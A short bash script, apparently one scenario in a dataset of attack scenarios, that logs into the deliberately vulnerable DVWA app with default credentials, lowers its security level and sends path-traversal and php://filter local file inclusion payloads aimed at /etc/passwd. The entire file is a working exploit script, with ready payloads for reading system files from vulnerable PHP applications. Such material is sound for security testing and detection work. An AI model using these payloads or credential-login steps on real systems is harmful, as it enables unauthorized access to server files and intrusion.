#!/usr/bin/env bash
# DVWA Local File Inclusion (low security level) -- distinct from the generic
# FileUpload/CmdInjection scenarios already in the dataset. Logs in, forces
# security level to "low" (deterministic vulnerability behavior), then attempts
# path-traversal file inclusion via the fi (file inclusion) module.
TARGET=${1:-192.0.2.141}
COOKIES="/tmp/dvwa_lfi_$$.txt"

TOKEN=$(curl -s -c "$COOKIES" "http://$TARGET:8081/login.php" | grep -oE "user_token' value='[a-f0-9]*" | grep -oE '[a-f0-9]{32}')
curl -s -b "$COOKIES" -c "$COOKIES" -X POST "http://$TARGET:8081/login.php" \
  --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "Login=Login" --data-urlencode "user_token=$TOKEN" -o /dev/null

curl -s -b "$COOKIES" -X POST "http://$TARGET:8081/security.php" \
  --data-urlencode "security=low" --data-urlencode "seclev_submit=Submit" -o /dev/null

echo "[DVWA-LFI] Attempting local file inclusion..."
for path in "../../../../../../etc/passwd" "....//....//....//etc/passwd" "php://filter/convert.base64-encode/resource=../../../../etc/passwd"; do
  curl -s --max-time 8 -b "$COOKIES" "http://$TARGET:8081/vulnerabilities/fi/?page=$path" \
    -o /dev/null -w "page=$path -> %{http_code}\n"
done
rm -f "$COOKIES"
